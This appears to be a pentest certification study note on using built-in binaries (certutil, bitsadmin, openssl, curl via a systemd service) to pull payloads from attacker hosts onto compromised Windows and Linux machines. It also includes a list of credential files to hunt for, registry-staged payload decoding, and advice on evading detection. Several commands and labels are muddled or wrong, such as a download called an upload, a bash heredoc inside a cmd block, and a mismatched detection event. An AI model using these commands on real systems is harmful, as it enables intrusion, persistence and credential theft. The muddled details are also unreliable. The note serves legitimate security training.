```markdown
---
tags:
  - cpts
  - penetration-testing
  - living-off-the-land-binaries
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# Living off the Land File Transfers

> **🎯 Objective:** Understand and utilize LOLBins (Living Off The Land Binaries) for file transfers in Windows and Linux environments.

---

## 📋 Overview

The phrase "Living off the land" was coined by Christopher Campbell (@obscuresec) & Matt Graeber (@mattifestation) at DerbyCon 3. The term LOLBins refers to legitimate system binaries that can be abused for malicious purposes, such as file transfers.

**Key Resources:**
- **LOLBAS Project** - For Windows Binaries (https://lolbas-project.github.io/)
- **GTFOBins** - For Linux Binaries (https://gtfobins.github.io/)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
which wget curl nc openssl base64 python perl ruby
where certutil bitsadmin powershell wmic
```

### Service-Specific Enumeration
N/A

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Unrestricted use of certutil.exe | Data exfiltration, malware delivery | High |
| Lack of monitoring for BITSadmin usage | Unauthorized file transfers | Medium |
| Missing application whitelisting policies | Increased risk of LOLBin abuse | Low |

### Misconfiguration Checklist
- [ ] Unrestricted access to `certutil.exe`
- [ ] No logging or monitoring for `bitsadmin` commands
- [ ] Inadequate network restrictions on HTTP/HTTPS ports

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: CertUtil Download
```cmd
# Start Netcat listener on attack host
nc -lvnp 8000

# Upload file from Windows target
certutil.exe -verifyctl -split -f http://192.168.49.128:8000/nc.exe
```

### Attack Vector 2: BITSadmin Download
```cmd
bitsadmin /transfer wcb /priority foreground http://10.10.10.32:8000/nc.exe C:\Users\htb-student\Desktop\nc.exe
```

### Attack Vector 3: OpenSSL Transfer (Linux)
```bash
# Setup SSL server on attack host
openssl req -newkey rsa:2048 -nodes -keyout key.pem -x509 -days 365 -out certificate.pem
openssl s_server -quiet -accept 80 -cert certificate.pem -key key.pem < /tmp/LinEnum.sh

# Download file on target host
openssl s_client -connect 10.10.10.32:80 -quiet > LinEnum.sh
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```cmd
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion" /v "Update" /t REG_SZ /d "base64_encoded_data"
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion" /v "Update" | findstr "Update" | certutil -decode - decoded_file.exe
```

### Persistence & Lateral Movement
```cmd
# Create service for file transfer
cat > /tmp/download.service << EOF
[Unit]
Description=Download Service

[Service]
Type=oneshot
ExecStart=/bin/bash -c 'curl -o /tmp/payload http://10.10.10.32:8000/payload'

[Install]
WantedBy=multi-user.target
EOF

# Run service
systemctl --user daemon-reload
systemctl --user start download.service
```

---

## 🗺️ Exam Mental Model

```text
LOLBins -> CertUtil, BITSadmin, OpenSSL
Transfer Methods -> HTTP/HTTPS, SSL, Netcat
Persistence -> Registry Keys, Systemd Services
Detection Evasion -> Rename Binaries, Use Legitimate File Extensions
```

> [!SUCCESS] Living off the Land Rule of Thumb
> Always use legitimate system binaries to perform actions that appear normal.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Unrestricted certutil.exe usage | Monitor Process Creation Events (Event ID 4688) | Implement application whitelisting |
| BITSadmin file transfers | Monitor PowerShell Script Block Logging (Event ID 4104) | Restrict network access to HTTP/HTTPS ports |
| OpenSSL SSL server setup | Use EDR solutions for behavioral analysis | Deploy network monitoring tools |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. LOLBins are powerful and can be used for stealthy file transfers.
> 2. Always use legitimate-looking file names and extensions to avoid detection.
> 3. Document successful techniques for future reference.

---

## 🔗 Related Topics

- [[LOLBAS Project]]
- [[GTFOBins]]
- [[Application Whitelisting]]

---

## 🧪 Practice

- [ ] HTB Room: Living Off the Land
- [ ] CTF Challenge: LOLBin Transfer
- [ ] Reproduce exploit manually without tools
```